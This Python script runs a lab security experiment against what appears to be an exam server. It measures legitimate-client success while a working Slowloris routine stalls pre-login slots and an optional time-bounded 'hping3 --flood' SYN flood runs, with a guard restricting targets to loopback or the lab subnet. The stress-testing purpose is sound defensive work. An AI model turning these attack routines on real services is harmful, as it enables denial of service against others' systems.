"""Experiment E7 (Attack Side): Slowloris, NAT-ed Lab Lockout, and Isolated-Lab SYN Flood (Task B9)."""

from __future__ import annotations

import argparse
import asyncio
import ipaddress
import json
import shutil
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from experiments._server_proc import local_server
from experiments.capture import SystemCapture
from experiments.process_results import plot_security_impact, summarize_csv
from experiments.run_multi import run_repeats
from loadgen.runner import run_load_scenario


def assert_isolated_lab_target(host: str) -> None:
    """Safety guard: refuse attack tests against any non-loopback, non-labnet IP."""
    if host == "localhost":
        return
    ip = ipaddress.ip_address(host)
    lab_net = ipaddress.ip_network("172.28.0.0/16")
    if ip.is_loopback or ip in lab_net:
        return
    raise ValueError(f"Refusing attack experiment against non-isolated target IP: {host}")


async def _run_slowloris_attack(
    host: str,
    port: int,
    num_sockets: int,
    hold_s: float,
) -> int:
    """Open num_sockets and send incomplete 2-byte frames to stall pre-login slots."""
    writers: list[asyncio.StreamWriter] = []
    for _ in range(num_sockets):
        try:
            _, writer = await asyncio.wait_for(asyncio.open_connection(host, port), timeout=1.5)
            writer.write(b"\x00\x00")
            await writer.drain()
            writers.append(writer)
        except Exception:
            pass
    await asyncio.sleep(hold_s)
    for w in writers:
        try:
            w.close()
            await w.wait_closed()
        except Exception:
            pass
    return len(writers)


async def _e7_concurrent_run(
    *,
    host: str,
    port: int,
    legit_clients: int,
    slow_clients: int,
    hold_s: float,
    seed: int,
    csv_path: Path,
) -> tuple[dict[str, Any], int]:
    attack_task = (
        asyncio.create_task(_run_slowloris_attack(host, port, slow_clients, hold_s))
        if slow_clients > 0
        else None
    )
    await asyncio.sleep(0.1)
    load_res = await run_load_scenario(
        host=host,
        port=port,
        clients=legit_clients,
        mode="full_exam",
        burst_window_s=0.6,
        group_mode="lab",
        seed=seed,
        autosave_interval_s=0.02,
        heartbeat_interval_s=0.02,
        num_saves=2,
        disconnect_prob=0.0,
        slow_ratio=0.0,
        max_concurrency=min(128, legit_clients),
        csv_out=csv_path,
    )
    opened_attack = await attack_task if attack_task is not None else 0
    return load_res, opened_attack


def run_e7(
    *,
    local: bool,
    host: str,
    port: int,
    legit_clients: int,
    slow_clients: int,
    repeats: int,
    base_seed: int,
    isolated_lab: bool,
    syn_flood: bool,
    out_dir: Path,
    fig_dir: Path,
) -> dict[str, Any]:
    assert_isolated_lab_target(host)
    scenarios = [
        ("baseline_no_attack", 0, "600", "2.0"),
        ("nat_friendly_defended", slow_clients, "600", "0.5"),
        ("strict_ip_nat_lockout", slow_clients, "5", "8.0"),
    ]
    rows_out: list[dict[str, Any]] = []

    for scenario_name, atk_conns, max_prelogin_ip, prelogin_to in scenarios:

        def _one_run(seed: int, run_dir: Path) -> dict[str, Any]:
            csv_path = run_dir / "legit_nat_requests.csv"
            server_csv = run_dir / "server_metrics.csv"

            if local:
                extra = [
                    "--max-prelogin-per-ip",
                    max_prelogin_ip,
                    "--prelogin-timeout",
                    prelogin_to,
                    "--login-rate-per-ip",
                    "5000",
                ]
                with local_server(extra_args=extra, metrics_csv=server_csv) as (h, p, pid):
                    with SystemCapture(run_dir, port=p, interval_s=0.5, pid=pid):
                        load_res, opened = asyncio.run(
                            _e7_concurrent_run(
                                host=h,
                                port=p,
                                legit_clients=legit_clients,
                                slow_clients=atk_conns,
                                hold_s=1.2,
                                seed=seed,
                                csv_path=csv_path,
                            )
                        )
            else:
                hping_proc = None
                if syn_flood and isolated_lab and shutil.which("hping3"):
                    hping_proc = subprocess.Popen(
                        ["timeout", "4s", "hping3", "-S", "-p", str(port), "--flood", host],
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                    )
                try:
                    with SystemCapture(run_dir, port=port, interval_s=1.0):
                        load_res, opened = asyncio.run(
                            _e7_concurrent_run(
                                host=host,
                                port=port,
                                legit_clients=legit_clients,
                                slow_clients=atk_conns,
                                hold_s=2.0,
                                seed=seed,
                                csv_path=csv_path,
                            )
                        )
                finally:
                    if hping_proc is not None and hping_proc.poll() is None:
                        hping_proc.terminate()
                        time.sleep(0.2)

            summary = summarize_csv(csv_path)
            succ_pct = (100.0 * load_res["completed_clients"] / legit_clients) if legit_clients > 0 else 0.0
            return {
                "legit_success_pct": round(succ_pct, 2),
                "legit_p95_ms": summary["latency_p95_ms"],
                "legit_mean_ms": summary["latency_mean_ms"],
                "error_rate": summary["error_rate"],
                "attack_sockets_opened": opened,
            }

        agg = run_repeats(
            exp_name="e7_attack",
            config_name=scenario_name,
            repeats=repeats,
            base_seed=base_seed,
            out_root=out_dir,
            run_fn=_one_run,
        )
        agg["scenario"] = scenario_name
        rows_out.append(agg)

    fig_path = plot_security_impact(rows_out, fig_dir / "e7_security.png")
    payload = {
        "experiment": "E7_security_attack_side",
        "mode": "local" if local else "docker_isolated",
        "legit_clients": legit_clients,
        "slow_clients": slow_clients,
        "repeats": repeats,
        "configs": rows_out,
        "figure": str(fig_path),
    }
    (out_dir / "e7_security_summary.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")
    return payload


def main() -> None:
    parser = argparse.ArgumentParser(description="E7 Security Attack-Side Experiment (Isolated Lab Only)")
    parser.add_argument("--local", action="store_true")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=9000)
    parser.add_argument("--legit-clients", type=int, default=40)
    parser.add_argument("--slow-clients", type=int, default=15)
    parser.add_argument("--repeats", type=int, default=5)
    parser.add_argument("--base-seed", type=int, default=401)
    parser.add_argument("--isolated-lab", action="store_true", help="Confirm traffic stays in isolated Docker lab")
    parser.add_argument("--syn-flood", action="store_true", help="Run bounded hping3 SYN flood (Linux Docker only)")
    parser.add_argument("--out-dir", default="data/raw")
    parser.add_argument("--fig-dir", default="figures")
    args = parser.parse_args()

    res = run_e7(
        local=args.local,
        host=args.host,
        port=args.port,
        legit_clients=args.legit_clients,
        slow_clients=args.slow_clients,
        repeats=args.repeats,
        base_seed=args.base_seed,
        isolated_lab=args.isolated_lab,
        syn_flood=args.syn_flood,
        out_dir=Path(args.out_dir),
        fig_dir=Path(args.fig_dir),
    )
    print(json.dumps({"experiment": res["experiment"], "configs": len(res["configs"]), "figure": res["figure"]}, indent=2))


if __name__ == "__main__":
    main()
